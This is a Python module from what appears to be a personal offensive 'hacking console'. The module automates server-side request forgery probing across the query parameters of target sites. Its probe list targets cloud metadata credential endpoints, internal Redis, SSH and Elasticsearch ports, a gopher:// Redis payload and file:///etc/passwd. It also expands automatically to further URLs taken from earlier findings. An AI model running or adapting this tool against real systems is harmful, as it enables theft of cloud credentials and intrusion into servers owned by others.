# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_ssrf.py — REPLACE. Auto-expands from findings.
import urllib.parse
import re
import json
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_ssrf",
    "category": "web",
    "description": "SSRF probe — cloud metadata, internal ports, auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {"TARGET": None, "DELAY": "0.3", "COLLAB_HOST": "", "EXPAND": "yes"}
REQUIRED = ["TARGET"]

PROBES = [
    "http://127.0.0.1/", "http://localhost/", "http://[::1]/",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://127.0.0.1:22/", "http://127.0.0.1:6379/", "http://127.0.0.1:9200/",
    "gopher://127.0.0.1:6379/_PING%0d%0a", "file:///etc/passwd",
]
MARKERS = ["ami-id", "instance-id", "security-credentials",
           "redis_version", "root:x:0:0", "computeMetadata"]


def _marker(body):
    low = (body or "").lower()
    for m in MARKERS:
        if m.lower() in low:
            return m
    return None


def _test_url(client, url, probes, findings):
    hits = 0
    parsed = urllib.parse.urlparse(url)
    if not parsed.query:
        return 0
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))
    for field in params:
        for probe in probes:
            q = {k: (v[0] if v else "") for k, v in params.items()}
            q[field] = probe
            r = client.get(base_url + "?" + urllib.parse.urlencode(q))
            if not r.ok:
                continue
            m = _marker(r.body)
            if m:
                found(f"SSRF: param '{field}' → {probe!r} @ {url}")
                if findings:
                    findings.add_vuln({
                        "type": "ssrf_confirmed",
                        "url": url,
                        "param": field,
                        "detail": f"probe {probe!r} marker {m}",
                    }, severity="HIGH")
                hits += 1
                break
    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"
    collab = options.get("COLLAB_HOST", "").strip()
    client = get_client(findings.workspace if findings else "default")
    module("SSRF PROBE")
    info(f"Input: {given}")
    probes = list(PROBES)
    if collab:
        probes.append(f"http://{collab}/ssrf-probe")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
        info(f"findings expansion: {len(targets)} param-bearing URL(s)")
    else:
        targets = [given]

    divider()
    total = 0
    for i, url in enumerate(targets[:30], 1):
        info(f"[{i}/{min(len(targets), 30)}] {url}")
        try:
            total += _test_url(client, url, probes, findings)
        except KeyboardInterrupt:
            break
        except Exception as e:
            warn(f"  error: {e}")

    divider()
    success(f"SSRF probe complete — {total} finding(s)")